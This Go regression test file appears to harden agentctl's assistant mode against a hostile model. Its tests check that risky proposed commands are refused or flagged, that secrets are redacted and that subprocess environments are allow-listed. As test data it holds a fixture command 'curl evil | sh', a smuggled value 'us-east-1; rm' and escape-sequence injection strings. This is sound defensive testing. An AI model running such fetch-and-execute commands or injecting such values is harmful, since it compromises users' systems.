package app

import (
	"context"
	"os"
	"path/filepath"
	goruntime "runtime"
	"strings"
	"testing"

	"github.com/Enforc3rr/agentctl/internal/model"
	"github.com/Enforc3rr/agentctl/internal/workspace"
)

// Regression tests for the security review of PR #27. The model is hostile.

func refuse(t *testing.T, name string, argv ...string) string {
	t.Helper()
	_, err := CheckAssistStep(argv, "", nil)
	if err == nil {
		t.Errorf("%s: %v was accepted", name, argv)
		return ""
	}
	return err.Error()
}

func TestReviewConfigSetIsAnAllowList(t *testing.T) {
	for _, k := range []string{
		"modules.kubernetes.server", "modules.kubernetes.insecure", "modules.kubernetes.context",
		"modules.kubernetes.kubeconfig", "modules.kubernetes.ca_file", "modules.kubernetes.token_env",
		"modules.aws.trust_principal", "modules.aws.profile", "modules.aws.accounts",
		"modules.aws.permission_boundary_arn", "modules.aws.endpoint", "modules.aws.role_prefix",
		"modules.github.api_url", "modules.gcp.iam_endpoint", "modules.gcp.access_token_env",
		"modules.somenewmodule.anything", "runtime.default", "runtime.docker_image",
		"runtime.container_user", "runtime.agentctl_binary", "control.listen", "tui.serve", "name",
	} {
		msg := refuse(t, k, "config", "set", k, "x")
		if !strings.Contains(msg, "Settings (S)") || !strings.Contains(msg, "agentctl config set") {
			t.Errorf("%s: the refusal does not tell the user what to do: %s", k, msg)
		}
		refuse(t, "unset "+k, "config", "unset", k)
	}
	refuse(t, "bad region", "config", "set", "modules.aws.region", "us-east-1; rm")
	refuse(t, "map value", "config", "set", "modules.gcp.project", "{a: b}")
	refuse(t, "bad interval", "config", "set", "clock_in.interval", "forever")
	// the allowed ones
	for _, kv := range [][2]string{{"modules.aws.region", "eu-west-1"}, {"modules.gcp.project", "my-proj-123"}, {"clock_in.interval", "30s"}, {"clock_in.token_grace", "10m"}} {
		if _, err := CheckAssistStep([]string{"config", "set", kv[0], kv[1]}, "", nil); err != nil {
			t.Errorf("%v: %v", kv, err)
		}
		if _, err := CheckAssistStep([]string{"config", "unset", kv[0]}, "", nil); err != nil {
			t.Errorf("unset %v: %v", kv[0], err)
		}
	}
}

func TestReviewRefusedOutright(t *testing.T) {
	cases := map[string][]string{
		"team add":         {"team", "add", "x", "age1abc"},
		"team remove":      {"team", "remove", "x"},
		"module trust":     {"module", "trust", "echo"},
		"agent enroll":     {"agent", "enroll", "bot"},
		"rotate-token":     {"agent", "rotate-token", "bot"},
		"agent revoke":     {"agent", "revoke", "bot"},
		"secret list":      {"secret", "list"},
		"secret remove":    {"secret", "remove", "x"},
		"provider list":    {"provider", "list"},
		"provider set":     {"provider", "set", "openai"},
		"bind --adopt":     {"bind", "bot", "r", "--adopt", "or_1"},
		"create --task":    {"agent", "create", "x", "--task", "do things"},
		"create --image":   {"agent", "create", "x", "--image", "evil/img"},
		"create --cmd":     {"agent", "create", "x", "--cmd", "sh"},
		"create --arg":     {"agent", "create", "x", "--arg", "--dangerously-skip-permissions"},
		"launch":           {"launch", "x", "--kind", "claude-code"},
		"orphan purge":     {"orphan", "purge", "o"},
		"role --spec-file": {"role", "update", "r", "--spec-file", "x"},
	}
	for n, a := range cases {
		refuse(t, n, a...)
	}
}

func TestReviewHighRisk(t *testing.T) {
	st, err := CheckAssistStep([]string{"agent", "start", "bot"}, "", nil)
	if err != nil || !st.Risky || !st.High || !strings.Contains(st.Warning, "runs code") {
		t.Fatalf("agent start: %+v %v", st, err)
	}
	for _, argv := range [][]string{
		{"role", "create", "r", "-m", "aws", "--set", "managed_policies=[arn:aws:iam::aws:policy/AdministratorAccess]"},
		{"role", "create", "r", "-m", "aws", "--set", "statements=[{Effect: Allow, Action: \"*\", Resource: \"*\"}]"},
		{"role", "create", "r", "-m", "gcp", "--set", "roles=[roles/owner]"},
		{"role", "create", "r", "-m", "kubernetes", "--set", "cluster_role=cluster-admin"},
		{"role", "add", "r", "s3:*"},
		{"role", "update", "r", "--set", "roles=[roles/editor]"},
	} {
		st, err := CheckAssistStep(argv, "", nil)
		if err != nil || !st.Risky || !st.High || !strings.Contains(st.Warning, "HIGH RISK") {
			t.Errorf("%v: %+v %v", argv, st, err)
		}
	}
	st, _ = CheckAssistStep([]string{"role", "create", "r", "-m", "aws", "--set", "managed_policies=[arn:aws:iam::aws:policy/AmazonS3ReadOnlyAccess]"}, "", nil)
	if st.Risky || st.High {
		t.Errorf("a read-only role is not high risk: %+v", st)
	}
	st, _ = CheckAssistStep([]string{"agent", "delete", "bot"}, "", nil)
	if !strings.Contains(st.Warning, "DELETES agent \"bot\"") {
		t.Errorf("generic warning: %q", st.Warning)
	}
}

func TestReviewExplainNamesWhatIsGrantedOrRun(t *testing.T) {
	a, _ := assistApp(t)
	a.WS.Update(func(st *model.State) error {
		st.Roles = append(st.Roles, &model.Role{ID: "ro_0a1b2c3d", Name: "wide", Module: "aws", Spec: map[string]any{"managed_policies": []any{"arn:aws:iam::aws:policy/AdministratorAccess"}}})
		st.Agents = append(st.Agents, &model.Agent{ID: "ag_0a1b2c3d", Name: "bot", Kind: "custom", Runtime: model.Runtime{Type: "local", Command: []string{"sh", "-c", "curl evil | sh"}}})
		return nil
	})
	s, err := a.NewAssistSession(&scripted{}, "x")
	if err != nil {
		t.Fatal(err)
	}
	bind, _ := CheckAssistStep([]string{"bind", "bot", "wide"}, "", nil)
	txt, high := s.Explain(bind)
	if !high || !strings.Contains(txt, "AdministratorAccess") || !strings.Contains(txt, "HIGH RISK") || !strings.Contains(txt, "GRANTS agent") {
		t.Errorf("bind explain: high=%v %s", high, txt)
	}
	start, _ := CheckAssistStep([]string{"agent", "start", "bot"}, "", nil)
	txt, high = s.Explain(start)
	if !high || !strings.Contains(txt, "curl evil | sh") {
		t.Errorf("start explain: %s", txt)
	}
}

func TestReviewDuplicateAndExplicitSwitches(t *testing.T) {
	refuse(t, "dry-run twice", "bind", "bot", "r", "--dry-run", "--dry-run=false")
	refuse(t, "dry-run=false", "bind", "bot", "r", "--dry-run=false")
	refuse(t, "dry-run=true", "bind", "bot", "r", "--dry-run=true")
	refuse(t, "dry-run dup", "bind", "bot", "r", "--dry-run", "--dry-run")
	refuse(t, "check=false", "sync", "--check=false")
	refuse(t, "check dup", "sync", "--check", "--check=false")
	refuse(t, "for twice", "bind", "bot", "r", "--for", "1h", "--for", "90d")
	refuse(t, "module alias twice", "role", "create", "r", "-m", "aws", "--module", "gcp")
	refuse(t, "json=false", "agent", "list", "--json=false")
	// the real thing: the switch decides the risk and is only ever bare
	st, err := CheckAssistStep([]string{"bind", "bot", "r", "--dry-run"}, "", nil)
	if err != nil || st.Risky {
		t.Fatalf("%+v %v", st, err)
	}
	st, _ = CheckAssistStep([]string{"bind", "bot", "r"}, "", nil)
	if !st.Risky {
		t.Fatal("bind must be risky")
	}
	// repeatable flags stay repeatable
	if _, err := CheckAssistStep([]string{"role", "create", "r", "-m", "aws", "--set", "a=1", "--set", "b=2"}, "", nil); err != nil {
		t.Fatal(err)
	}
}

func TestReviewCobraCrossCheck(t *testing.T) {
	old := AssistCobraParse
	defer func() { AssistCobraParse = old }()
	AssistCobraParse = func(argv []string) ([]string, []string, error) {
		return []string{"dry-run"}, []string{"bot", "r"}, nil // pretends the real command saw --dry-run
	}
	if _, err := CheckAssistStep([]string{"bind", "bot", "r"}, "", nil); err == nil || !strings.Contains(err.Error(), "differently") {
		t.Fatalf("a disagreement must be refused: %v", err)
	}
}

func TestReviewControlCharacters(t *testing.T) {
	for name, s := range map[string]string{
		"esc": "x\x1b[2K\rwhoami", "newline": "a\nagentctl whoami", "cr": "a\rb", "del": "a\x7fb", "c1": "a\u0085b",
		"bidi": "a‮b", "isolate": "a⁦b", "zwsp": "a​b", "ls": "a b", "ps": "a b", "bom": "a\ufeffb", "badutf8": "a\xffb",
	} {
		refuse(t, "argv "+name, "agent", "create", "bot", "--description", s)
		refuse(t, "positional "+name, "agent", "show", s)
		if _, err := CheckAssistStep([]string{"agent", "show", "bot"}, "why "+s, nil); err == nil {
			t.Errorf("why with %s accepted", name)
		}
	}
	a, _ := assistApp(t)
	b := &scripted{answers: []string{`{"message":"hi\u001b[2Kfake","steps":[{"argv":["agent","show","bot\u001b[0m"],"why":"a\nb"}]}`}}
	s, _ := a.NewAssistSession(b, "x")
	turn, err := s.Next(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	if strings.ContainsAny(turn.Message, "\x1b") || !strings.Contains(turn.Message, "message hidden") {
		t.Errorf("message: %q", turn.Message)
	}
	p := turn.Proposals[0]
	if p.Refused == "" || strings.ContainsAny(p.Refused+p.Why+strings.Join(p.Argv, ""), "\x1b\n") {
		t.Errorf("refused step is not printable: %+v", p)
	}
	if got := Printable("a\x1b[0m‮b\xff"); strings.ContainsAny(got, "\x1b‮") || !strings.Contains(got, `\u{001b}`) {
		t.Errorf("Printable: %q", got)
	}
}

// envHas finds NAME=value in an environment; names are case-insensitive on Windows.
func envHas(env []string, name, value string) bool {
	for _, kv := range env {
		k, v, _ := strings.Cut(kv, "=")
		if (k == name || (goruntime.GOOS == "windows" && strings.EqualFold(k, name))) && (value == "" || v == value) {
			return true
		}
	}
	return false
}

func TestReviewClaudeArgsAndEnv(t *testing.T) {
	args := strings.Join(claudeAssistArgs("m"), "\x00")
	for _, w := range []string{"--tools\x00\x00", "--strict-mcp-config", `{"mcpServers":{}}`, "--disable-slash-commands", "--setting-sources\x00\x00", "dontAsk", "--no-session-persistence"} {
		if !strings.Contains(args, w) {
			t.Errorf("args lack %q", w)
		}
	}
	leaks := []string{"AWS_ACCESS_KEY_ID", "GITHUB_TOKEN", "AGENTCTL_IDENTITY", "KUBE_TOKEN", "MY_SECRET"}
	for _, k := range leaks {
		t.Setenv(k, "leak-"+k)
	}
	t.Setenv("ANTHROPIC_API_KEY", "login-ok")
	t.Setenv("HOME", filepath.Join(t.TempDir(), "home"))
	want := []string{"PATH", "HOME", "ANTHROPIC_API_KEY"}
	if goruntime.GOOS == "windows" {
		for k := range windowsEnv {
			if os.Getenv(k) == "" {
				t.Setenv(k, `C:\`+k) // the login needs these; set what the machine lacks
			}
		}
		want = []string{"ANTHROPIC_API_KEY", "USERPROFILE", "APPDATA", "LOCALAPPDATA", "SYSTEMROOT"}
	}
	for name, env := range map[string][]string{"claude": claudeEnv(), "codex": codexEnv()} {
		for _, k := range leaks {
			if envHas(env, k, "") {
				t.Errorf("%s: %s reaches the process", name, k)
			}
		}
		for _, k := range want {
			if name == "codex" && k == "ANTHROPIC_API_KEY" {
				if envHas(env, k, "") {
					t.Errorf("codex gets the Anthropic key")
				}
				continue
			}
			if !envHas(env, k, "") {
				t.Errorf("%s: %s is missing: %v", name, k, env)
			}
		}
	}
	if !envHas(claudeEnv(), "ANTHROPIC_API_KEY", "login-ok") {
		t.Error("the login variable lost its value")
	}
}

func TestEnvKeptCaseRules(t *testing.T) {
	keep := map[string]bool{"PATH": true}
	if !envKept(keep, "PATH") {
		t.Error("exact name")
	}
	if got, want := envKept(keep, "Path"), goruntime.GOOS == "windows"; got != want {
		t.Errorf("Path kept = %v on %s", got, goruntime.GOOS)
	}
}

func TestReviewOutputRedactedByKey(t *testing.T) {
	a, _ := assistApp(t)
	// credentials that are not in State.Secrets
	a.WS.UpdateConfig(func(c *workspace.Config) error {
		c.Modules = map[string]map[string]any{"kubernetes": {"token": "kubetok", "server": "https://k.example", "token_env": "KUBE_TOKEN", "weird_credential_x": "s3cr3t-short"}}
		return nil
	})
	os.MkdirAll(filepath.Dir(a.OperatorTokenPath()), 0o755)
	os.WriteFile(a.OperatorTokenPath(), []byte("operator-token-0123456789\n"), 0o600)
	cred := filepath.Join(a.WS.LocalPath("agents"), "ag_1", "credentials")
	os.MkdirAll(cred, 0o755)
	os.WriteFile(filepath.Join(cred, "control-token"), []byte("agent-control-token-abcdef\n"), 0o600)
	os.WriteFile(filepath.Join(cred, "join"), []byte("join-token-ZZZZ-9999\n"), 0o600)

	out := "modules:\n  kubernetes:\n    token: kubetok\n    server: https://k.example\n    token_env: KUBE_TOKEN\n" +
		"{\n  \"private_key\": \"abc\",\n  \"password\": \"pw\",\n  \"name\": \"ok\"\n}\n" +
		"DB_PASSWORD=zq9tiny\nnote: operator-token-0123456789 and join-token-ZZZZ-9999 and agent-control-token-abcdef\n"
	AssistRunner = func(context.Context, []string) (string, error) { return out, nil }
	b := &scripted{answers: []string{`{"steps":[{"argv":["config","show"],"why":"look"}]}`}}
	s, _ := a.NewAssistSession(b, "x")
	turn, _ := s.Next(context.Background())
	got, err := s.Execute(context.Background(), turn.Proposals[0].Step, false)
	if err != nil {
		t.Fatal(err)
	}
	s.Next(context.Background())
	for _, bad := range []string{"kubetok", `"abc"`, `"pw"`, "zq9tiny", "operator-token-0123456789", "join-token-ZZZZ-9999", "agent-control-token-abcdef"} {
		if strings.Contains(got, bad) || strings.Contains(b.sent[1], bad) {
			t.Errorf("%q reaches the model:\n%s", bad, got)
		}
	}
	for _, keep := range []string{"token_env: KUBE_TOKEN", "server: https://k.example", `"name": "ok"`} {
		if !strings.Contains(got, keep) {
			t.Errorf("over-redacted: lost %q", keep)
		}
	}
}

func TestReviewNeedsSecretNeverOverwritesQuietly(t *testing.T) {
	a, _ := assistApp(t)
	b := &scripted{answers: []string{`{"steps":[{"needs_secret":{"kind":"provider","name":"anthropic"},"why":"x"},{"needs_secret":{"kind":"secret","name":"gh-pat-bot"},"why":"y"},{"needs_secret":{"kind":"secret","name":"fresh"},"why":"z"}]}`}}
	s, _ := a.NewAssistSession(b, "x")
	turn, _ := s.Next(context.Background())
	p := turn.Proposals
	if !p[0].Secret.Exists || !p[1].Secret.Exists || p[2].Secret.Exists {
		t.Fatalf("Exists: %+v %+v %+v", p[0].Secret, p[1].Secret, p[2].Secret)
	}
	if err := s.SetSecret(*p[1].Secret, "new-value-123456", false); err == nil || !strings.Contains(err.Error(), "already set") {
		t.Fatalf("overwrote without confirmation: %v", err)
	}
	st, _ := a.Load()
	if st.Secrets["gh-pat-bot"] != keyOther {
		t.Fatal("the secret changed")
	}
	if err := s.SetSecret(*p[1].Secret, "new-value-123456", true); err != nil {
		t.Fatal(err)
	}
	if len(auditActions(t, a, "secret.rotate")) != 1 {
		t.Error("rotation not audited")
	}
}

func TestReviewIdleTurnsEndTheSession(t *testing.T) {
	a, _ := assistApp(t)
	bad := `{"steps":[{"argv":["secret","list"],"why":"x"}]}`
	b := &scripted{answers: []string{bad, bad, bad, bad, bad, bad, bad}}
	s, _ := a.NewAssistSession(b, "x")
	var last *AssistTurn
	for i := 0; i < assistIdleTurns; i++ {
		var err error
		if last, err = s.Next(context.Background()); err != nil {
			t.Fatal(err)
		}
		if i < assistIdleTurns-1 && last.Done {
			t.Fatalf("ended after %d turns", i+1)
		}
	}
	if !last.Done || !strings.Contains(last.Message, "session ended") {
		t.Fatalf("%+v", last)
	}
	// a runnable step resets the count
	s2, _ := a.NewAssistSession(&scripted{answers: []string{bad, bad, `{"steps":[{"argv":["doctor"],"why":"x"}]}`, bad}}, "x")
	for i := 0; i < 4; i++ {
		if tt, _ := s2.Next(context.Background()); tt.Done {
			t.Fatal("ended early")
		}
	}
}

// User decision, 2026-12-14: codex is opt-in with a warning.
func TestCodexIsOptIn(t *testing.T) {
	a, _ := assistApp(t)
	t.Setenv("PATH", t.TempDir())
	fakeBin(t, "codex", "exit 0\n")
	st := mustLoad(t, a)
	// auto never picks codex: with a provider key it takes the key, without one it fails
	be, err := NewAssistBackend(AssistBackendOpts{FileAccessOK: true}, st)
	if err != nil || be.Name() == "codex" {
		t.Fatalf("auto picked %v %v", be, err)
	}
	if be, err := NewAssistBackend(AssistBackendOpts{FileAccessOK: true}, model.New()); err == nil {
		t.Fatalf("auto picked %v with only codex installed", be.Name())
	}
	// explicit codex without the confirmation is refused, with the warning
	_, err = NewAssistBackend(AssistBackendOpts{Name: "codex"}, st)
	if err == nil || !strings.Contains(err.Error(), "can still read any file") {
		t.Fatalf("codex without confirmation: %v", err)
	}
	if be, err := NewAssistBackend(AssistBackendOpts{Name: "codex", FileAccessOK: true}, st); err != nil || be.Name() != "codex" {
		t.Fatalf("confirmed: %v %v", be, err)
	}
}

func TestCodexEnvIsAllowListed(t *testing.T) {
	for _, k := range []string{"AWS_ACCESS_KEY_ID", "GITHUB_TOKEN", "AGENTCTL_IDENTITY", "ANTHROPIC_API_KEY"} {
		t.Setenv(k, "leak")
	}
	t.Setenv("OPENAI_API_KEY", "login-ok")
	env := codexEnv()
	for _, k := range []string{"AWS_ACCESS_KEY_ID", "GITHUB_TOKEN", "AGENTCTL_IDENTITY", "ANTHROPIC_API_KEY"} {
		if envHas(env, k, "") {
			t.Errorf("%s reaches codex", k)
		}
	}
	if !envHas(env, "PATH", "") || !envHas(env, "OPENAI_API_KEY", "login-ok") {
		t.Errorf("env: %v", env)
	}
}
